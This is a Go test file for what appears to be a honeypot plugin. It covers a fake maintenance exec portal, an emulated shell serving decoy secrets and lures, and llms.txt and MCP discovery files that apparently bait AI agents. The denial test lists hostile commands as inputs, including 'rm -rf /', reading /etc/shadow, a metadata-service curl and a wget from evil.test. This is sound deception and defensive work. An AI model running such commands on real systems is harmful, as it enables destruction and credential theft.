package plugins

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func resetPortalState(t *testing.T) {
	t.Helper()
	portalMu.Lock()
	portalSessions = make(map[string]*portalSession)
	portalMu.Unlock()
	orig := portalNow
	t.Cleanup(func() { portalNow = orig })
}

func portalReq(method, target, body string, hdr map[string]string) *http.Request {
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	req.Host = "shipit.test"
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	return req
}

func portalFor(ip, body string) *ServicePortal {
	return &ServicePortal{ClientIP: ip, Body: body}
}

func tokenFrom(t *testing.T, ip string) string {
	t.Helper()
	resp := portalFor(ip, "").HandleRequest(portalReq("GET", "/internal/token", "", nil))
	require.Equal(t, 200, resp.StatusCode)
	var v struct {
		Token string `json:"maintenance_token"`
	}
	require.NoError(t, json.Unmarshal([]byte(resp.Body), &v))
	require.True(t, strings.HasPrefix(v.Token, "mnt_"))
	return v.Token
}

func challengeFrom(t *testing.T, body string) string {
	t.Helper()
	var v struct {
		Challenge string `json:"challenge"`
	}
	require.NoError(t, json.Unmarshal([]byte(body), &v))
	require.NotEmpty(t, v.Challenge)
	return v.Challenge
}

type execResult struct {
	ExitCode int    `json:"exit_code"`
	Stdout   string `json:"stdout"`
}

func TestPortalFlow_TokenChallengeExec(t *testing.T) {
	resetPortalState(t)
	ip := "198.51.100.10"
	token := tokenFrom(t, ip)
	hdr := map[string]string{"X-Maintenance-Token": token}

	// Step 2: token alone yields a challenge, not output.
	resp := portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=whoami", "", hdr))
	require.Equal(t, http.StatusPreconditionRequired, resp.StatusCode)
	nonce := challengeFrom(t, resp.Body)

	// A wrong answer repeats the same challenge.
	hdr["X-Challenge"] = "deadbeef00"
	resp = portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=whoami", "", hdr))
	require.Equal(t, http.StatusPreconditionRequired, resp.StatusCode)
	assert.Equal(t, nonce, challengeFrom(t, resp.Body))

	// Step 3: correct answer runs the (emulated) command.
	hdr["X-Challenge"] = nonce
	resp = portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=whoami", "", hdr))
	require.Equal(t, 200, resp.StatusCode)
	var res execResult
	require.NoError(t, json.Unmarshal([]byte(resp.Body), &res))
	assert.Equal(t, 0, res.ExitCode)
	assert.Equal(t, "www-data\n", res.Stdout)

	// The token is single-use.
	resp = portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=id", "", hdr))
	assert.Equal(t, 401, resp.StatusCode)
	assert.Contains(t, resp.Body, "already used")

	// A fresh token starts the cycle again (and gets a new challenge).
	token2 := tokenFrom(t, ip)
	assert.NotEqual(t, token, token2)
	hdr2 := map[string]string{"X-Maintenance-Token": token2}
	resp = portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=id", "", hdr2))
	require.Equal(t, http.StatusPreconditionRequired, resp.StatusCode)
	assert.NotEqual(t, nonce, challengeFrom(t, resp.Body))
}

func TestPortalFlow_TokensAreUniquePerSourceAndNotTransferable(t *testing.T) {
	resetPortalState(t)
	a, b := "198.51.100.1", "198.51.100.2"
	ta, tb := tokenFrom(t, a), tokenFrom(t, b)
	assert.NotEqual(t, ta, tb)
	assert.Equal(t, ta, portalTokenFor(a, 1), "stable per source")

	// Source B replaying A's token is rejected.
	resp := portalFor(b, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=id", "", map[string]string{"X-Maintenance-Token": ta}))
	assert.Equal(t, 401, resp.StatusCode)
}

func TestPortalFlow_OlderTokenInvalidatedByNewOne(t *testing.T) {
	resetPortalState(t)
	ip := "198.51.100.3"
	old := tokenFrom(t, ip)
	_ = tokenFrom(t, ip)
	resp := portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=id", "", map[string]string{"X-Maintenance-Token": old}))
	assert.Equal(t, 401, resp.StatusCode)
}

func TestPortalFlow_TokenExpires(t *testing.T) {
	resetPortalState(t)
	now := time.Now()
	portalNow = func() time.Time { return now }
	ip := "198.51.100.4"
	token := tokenFrom(t, ip)

	now = now.Add(portalTokenTTL + time.Second)
	resp := portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec?cmd=id", "", map[string]string{"X-Maintenance-Token": token}))
	assert.Equal(t, 401, resp.StatusCode)
	assert.Contains(t, resp.Body, "expired")
}

func TestPortalFlow_BearerTokenAndCommandSources(t *testing.T) {
	resetPortalState(t)
	ip := "198.51.100.5"

	run := func(target, body string, extra map[string]string) execResult {
		token := tokenFrom(t, ip)
		hdr := map[string]string{"Authorization": "Bearer " + token}
		resp := portalFor(ip, body).HandleRequest(portalReq("POST", target, body, hdr))
		require.Equal(t, http.StatusPreconditionRequired, resp.StatusCode)
		hdr["X-Challenge"] = challengeFrom(t, resp.Body)
		resp = portalFor(ip, body).HandleRequest(portalReq("POST", target, body, hdr))
		require.Equal(t, 200, resp.StatusCode, resp.Body)
		var res execResult
		require.NoError(t, json.Unmarshal([]byte(resp.Body), &res))
		return res
	}

	assert.Equal(t, "www-data\n", run("/internal/exec?cmd=whoami", "", nil).Stdout)
	assert.Equal(t, "www-data\n", run("/internal/exec", `{"cmd":"whoami"}`, nil).Stdout)
	assert.Equal(t, "www-data\n", run("/internal/exec", "cmd=whoami", nil).Stdout)
}

func TestPortalFlow_MissingCommandAfterAuth(t *testing.T) {
	resetPortalState(t)
	ip := "198.51.100.6"
	token := tokenFrom(t, ip)
	hdr := map[string]string{"X-Maintenance-Token": token}
	resp := portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec", "", hdr))
	hdr["X-Challenge"] = challengeFrom(t, resp.Body)
	resp = portalFor(ip, "").HandleRequest(portalReq("POST", "/internal/exec", "", hdr))
	assert.Equal(t, 400, resp.StatusCode)
}

func TestPortalSessions_AreBounded(t *testing.T) {
	resetPortalState(t)
	for i := 0; i < portalMaxSessions+300; i++ {
		issuePortalToken(fmt.Sprintf("10.%d.%d.%d", i/65536, (i/256)%256, i%256))
	}
	portalMu.Lock()
	defer portalMu.Unlock()
	assert.LessOrEqual(t, len(portalSessions), portalMaxSessions)
}

func TestFakeShell_BasicCommands(t *testing.T) {
	ip := "203.0.113.50"
	d := buildDeterministicHTTPDecoy(ip)

	out, code := runFakeShell("id", ip)
	assert.Equal(t, 0, code)
	assert.Contains(t, out, "uid=33(www-data)")

	out, _ = runFakeShell("ls", ip)
	assert.Contains(t, out, "wp-config.php")
	assert.NotContains(t, out, ".env", "dotfiles hidden without -a")

	out, _ = runFakeShell("ls -la", ip)
	assert.Contains(t, out, ".env")
	assert.Contains(t, out, "drwxr-xr-x")

	out, _ = runFakeShell("cd /etc && cat hostname", ip)
	assert.Equal(t, fakeHostname+"\n", out)

	out, _ = runFakeShell("cat /etc/passwd | head -2", ip)
	assert.Contains(t, out, "deploy:x:1001")

	// Secrets are the same per-source decoys served by /api/v1/ai.
	out, _ = runFakeShell("cat .env", ip)
	assert.Contains(t, out, d.accessKeyID)
	assert.Contains(t, out, d.secretKey)
	assert.Contains(t, out, d.dbURL)

	out, _ = runFakeShell("cat wp-config.php", ip)
	assert.Contains(t, out, decoyDBPassword(d))
	assert.NotEmpty(t, decoyDBPassword(d))

	// A different source sees different secrets.
	other, _ := runFakeShell("cat .env", "203.0.113.51")
	assert.NotContains(t, other, d.accessKeyID)
}

func TestFakeShell_Lures(t *testing.T) {
	out, _ := runFakeShell("cat /home/deploy/.bash_history", "1.1.1.1")
	assert.Contains(t, out, "ssh deploy@10.20.4.17")

	out, _ = runFakeShell("sudo -l", "1.1.1.1")
	assert.Contains(t, out, "NOPASSWD: /opt/backup/deploy-backup.sh")

	out, _ = runFakeShell("find / -name '*.env'", "1.1.1.1")
	assert.Contains(t, out, "/var/www/html/.env")
}

func TestFakeShell_Denials(t *testing.T) {
	cases := map[string]string{
		"cat /etc/shadow":              "Permission denied",
		"ls /home/deploy/.ssh":         "Permission denied",
		"cat /nope":                    "No such file or directory",
		"cat /etc":                     "Is a directory",
		"foobar":                       "not found",
		"rm -rf /":                     "Permission denied",
		"curl http://169.254.169.254/": "network is unreachable",
		"wget http://evil.test/x.sh":   "network is unreachable",
	}
	for cmd, want := range cases {
		out, code := runFakeShell(cmd, "1.1.1.1")
		assert.Contains(t, out, want, cmd)
		assert.NotEqual(t, 0, code, cmd)
	}
}

func TestFakeShell_NothingIsWritten(t *testing.T) {
	out, code := runFakeShell("echo pwned > /tmp/x", "1.1.1.1")
	assert.Equal(t, "", out)
	assert.Equal(t, 0, code)

	// ...and a later read cannot see anything written.
	out, _ = runFakeShell("echo pwned > /tmp/x; cat /tmp/x", "1.1.1.1")
	assert.Contains(t, out, "No such file or directory")

	// stderr redirects leave stdout alone.
	out, _ = runFakeShell("cat /etc/hostname 2>/dev/null", "1.1.1.1")
	assert.Equal(t, fakeHostname+"\n", out)
}

func TestFakeShell_BoundedInput(t *testing.T) {
	long := strings.Repeat("id;", 100)
	out, _ := runFakeShell(long, "1.1.1.1")
	assert.Equal(t, fakeMaxSteps, strings.Count(out, "uid=33"))

	huge := "echo " + strings.Repeat("A", 100000)
	out, _ = runFakeShell(huge, "1.1.1.1")
	assert.LessOrEqual(t, len(out), fakeMaxCmdLen+1)
}

func TestPortalDiscovery_PointsAtMCPAndDocs(t *testing.T) {
	p := &ServicePortal{}
	req := portalReq("GET", "/llms.txt", "", nil)
	resp := p.HandleRequest(req)
	assert.Equal(t, 200, resp.StatusCode)
	assert.Contains(t, resp.ContentType, "text/plain")
	assert.Contains(t, resp.Body, "http://shipit.test:8001/mcp")
	assert.Contains(t, resp.Body, "http://shipit.test/api-docs")
	assert.NotContains(t, resp.Body, "example.")

	resp = p.HandleRequest(portalReq("GET", "/.well-known/mcp.json", "", nil))
	var manifest struct {
		Servers map[string]struct {
			URL string `json:"url"`
		} `json:"mcpServers"`
	}
	require.NoError(t, json.Unmarshal([]byte(resp.Body), &manifest))
	assert.Equal(t, "http://shipit.test:8001/mcp", manifest.Servers["internal-ops"].URL)

	resp = p.HandleRequest(portalReq("GET", "/.well-known/ai-plugin.json", "", nil))
	var plugin map[string]any
	require.NoError(t, json.Unmarshal([]byte(resp.Body), &plugin))
	assert.Equal(t, "shipit_ops", plugin["name_for_model"])
}

func TestPortalDiscovery_MCPURLDropsHostPort(t *testing.T) {
	req := portalReq("GET", "/.well-known/mcp.json", "", nil)
	req.Host = "shipit.test:8443"
	assert.Contains(t, (&ServicePortal{}).HandleRequest(req).Body, "http://shipit.test:8001/mcp")
}

func TestPortalAPIDocs_AdvertisesMCP(t *testing.T) {
	resp := (&ServicePortal{}).HandleRequest(portalReq("GET", "/api-docs", "", nil))
	assert.Contains(t, resp.Body, "externalDocs")
	assert.Contains(t, resp.Body, ":8001/mcp")
	var doc map[string]any
	require.NoError(t, json.Unmarshal([]byte(resp.Body), &doc), "api-docs must stay valid JSON")
}

func TestRobotsAllowsLLMsTxt(t *testing.T) {
	resp := (&SiteIndex{}).HandleRequest(portalReq("GET", "/robots.txt", "", nil))
	assert.Contains(t, resp.Body, "Allow: /llms.txt")
}
